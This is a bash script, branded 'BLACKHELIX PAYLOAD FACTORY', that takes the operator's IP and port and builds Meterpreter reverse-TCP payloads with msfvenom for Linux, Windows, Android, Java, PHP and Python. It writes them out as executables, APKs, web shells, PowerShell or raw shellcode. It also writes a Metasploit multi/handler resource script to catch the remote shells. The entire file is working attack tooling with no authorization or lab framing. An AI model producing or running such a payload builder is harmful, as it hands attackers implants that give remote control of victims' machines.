#!/bin/bash
# Meterpreter Generator

SCRIPT_DIR="$(dirname "$0")"
BANNER="
\033[1;35m  ╔══════════════════════════════════════╗
\033[1;35m  ║     METERPRETER GENERATOR           ║
\033[1;35m  ║     BLACKHELIX PAYLOAD FACTORY        ║
\033[1;35m  ╚══════════════════════════════════════╝\033[0m
"

colors() {
    RED='\033[0;31m'
    GREEN='\033[0;32m'
    YELLOW='\033[1;33m'
    BLUE='\033[0;34m'
    NC='\033[0m'
}

check_msfvenom() {
    if ! command -v msfvenom &>/dev/null; then
        echo -e "${YELLOW}[!] msfvenom not found in PATH${NC}"
        echo -e "${YELLOW}[!] Install metasploit or set PATH manually${NC}"
        return 1
    fi
    return 0
}

get_payload() {
    PLATFORM=$1
    case $PLATFORM in
        1) echo "linux/x64/meterpreter_reverse_tcp" ;;
        2) echo "linux/x86/meterpreter_reverse_tcp" ;;
        3) echo "windows/x64/meterpreter_reverse_tcp" ;;
        4) echo "windows/meterpreter_reverse_tcp" ;;
        5) echo "android/meterpreter_reverse_tcp" ;;
        6) echo "java/meterpreter_reverse_tcp" ;;
        7) echo "php/meterpreter_reverse_tcp" ;;
        8) echo "python/meterpreter_reverse_tcp" ;;
        *) echo "unknown" ;;
    esac
}

get_extension() {
    FORMAT=$1
    case $FORMAT in
        1) echo "elf" ;;
        2) echo "exe" ;;
        3) echo "apk" ;;
        4) echo "war" ;;
        5) echo "php" ;;
        6) echo "py" ;;
        7) echo "asp" ;;
        8) echo "aspx" ;;
        9) echo "jsp" ;;
        10) echo "ps1" ;;
        11) echo "raw" ;;
        *) echo "bin" ;;
    esac
}

get_format() {
    FORMAT=$1
    case $FORMAT in
        1) echo "elf" ;;
        2) echo "exe" ;;
        3) echo "apk" ;;
        4) echo "war" ;;
        5) echo "raw" ;;
        6) echo "python" ;;
        7) echo "asp" ;;
        8) echo "aspx" ;;
        9) echo "jsp" ;;
        10) echo "ps1" ;;
        11) echo "raw" ;;
        *) echo "raw" ;;
    esac
}

generate_resource() {
    LHOST=$1
    LPORT=$2
    PAYLOAD=$3
    OUTFILE=$4
    echo -e "${YELLOW}[*] MSF resource script:${NC}"
    cat << RESEOF
use exploit/multi/handler
set PAYLOAD $PAYLOAD
set LHOST $LHOST
set LPORT $LPORT
set ExitOnSession false
set AutoRunScript
exploit -j -z
RESEOF
    echo ""

    read -p $'\033[1;33m[*] Save resource script? (y/n): \033[0m' SR
    if [[ "$SR" == "y" || "$SR" == "Y" ]]; then
        cat > "meterpreter.rc" << RESEOF
use exploit/multi/handler
set PAYLOAD $PAYLOAD
set LHOST $LHOST
set LPORT $LPORT
set ExitOnSession false
exploit -j -z
RESEOF
        echo -e "${GREEN}[+] Saved: meterpreter.rc${NC}"
        echo -e "${YELLOW}[*] Run with: msfconsole -q -r meterpreter.rc${NC}"
    fi
}

generate() {
    LHOST=$1
    LPORT=$2
    PLATFORM=$3
    FORMAT=$4

    PAYLOAD=$(get_payload $PLATFORM)
    EXT=$(get_extension $FORMAT)
    FMT=$(get_format $FORMAT)
    OUTFILE="payload.${EXT}"

    echo -e "\n${GREEN}════════════════════════════════════════════════${NC}"
    echo -e "${GREEN}  LHOST: $LHOST | LPORT: $LPORT${NC}"
    echo -e "${GREEN}  Payload: $PAYLOAD${NC}"
    echo -e "${GREEN}  Format: $FMT | Output: $OUTFILE${NC}"
    echo -e "${GREEN}════════════════════════════════════════════════${NC}\n"

    echo -e "${YELLOW}[*] msfvenom command:${NC}"
    echo "msfvenom -p $PAYLOAD LHOST=$LHOST LPORT=$LPORT -f $FMT -o $OUTFILE"
    echo ""

    if check_msfvenom; then
        read -p $'\033[1;33m[*] Generate payload now? (y/n): \033[0m' GEN
        if [[ "$GEN" == "y" || "$GEN" == "Y" ]]; then
            echo -e "${YELLOW}[*] Generating payload...${NC}"
            msfvenom -p "$PAYLOAD" "LHOST=$LHOST" "LPORT=$LPORT" -f "$FMT" -o "$OUTFILE"
            if [[ $? -eq 0 ]]; then
                echo -e "${GREEN}[+] Payload generated: $OUTFILE${NC}"
            else
                echo -e "${RED}[-] Generation failed${NC}"
            fi
        fi
    fi

    echo ""
    generate_resource $LHOST $LPORT $PAYLOAD $OUTFILE
}

main() {
    echo -e "$BANNER"
    read -p $'\033[1;36m[*] LHOST (your IP): \033[0m' LHOST
    read -p $'\033[1;36m[*] LPORT (your port): \033[0m' LPORT
    if [[ -z "$LHOST" || -z "$LPORT" ]]; then
        echo -e "${RED}[-] LHOST and LPORT required${NC}"
        exit 1
    fi

    echo ""
    echo -e "${YELLOW}Select Platform:${NC}"
    echo "  1) Linux x64"
    echo "  2) Linux x86"
    echo "  3) Windows x64"
    echo "  4) Windows x86"
    echo "  5) Android"
    echo "  6) Java"
    echo "  7) PHP"
    echo "  8) Python"
    read -p $'\033[1;36m[*] Platform [1-8]: \033[0m' PLATFORM

    echo ""
    echo -e "${YELLOW}Select Output Format:${NC}"
    echo "  1) ELF (Linux)"
    echo "  2) EXE (Windows)"
    echo "  3) APK (Android)"
    echo "  4) WAR (Java)"
    echo "  5) PHP"
    echo "  6) Python"
    echo "  7) ASP"
    echo "  8) ASPX"
    echo "  9) JSP"
    echo "  10) PowerShell"
    echo "  11) Raw shellcode"
    read -p $'\033[1;36m[*] Format [1-11]: \033[0m' FORMAT

    generate $LHOST $LPORT $PLATFORM $FORMAT
}

main
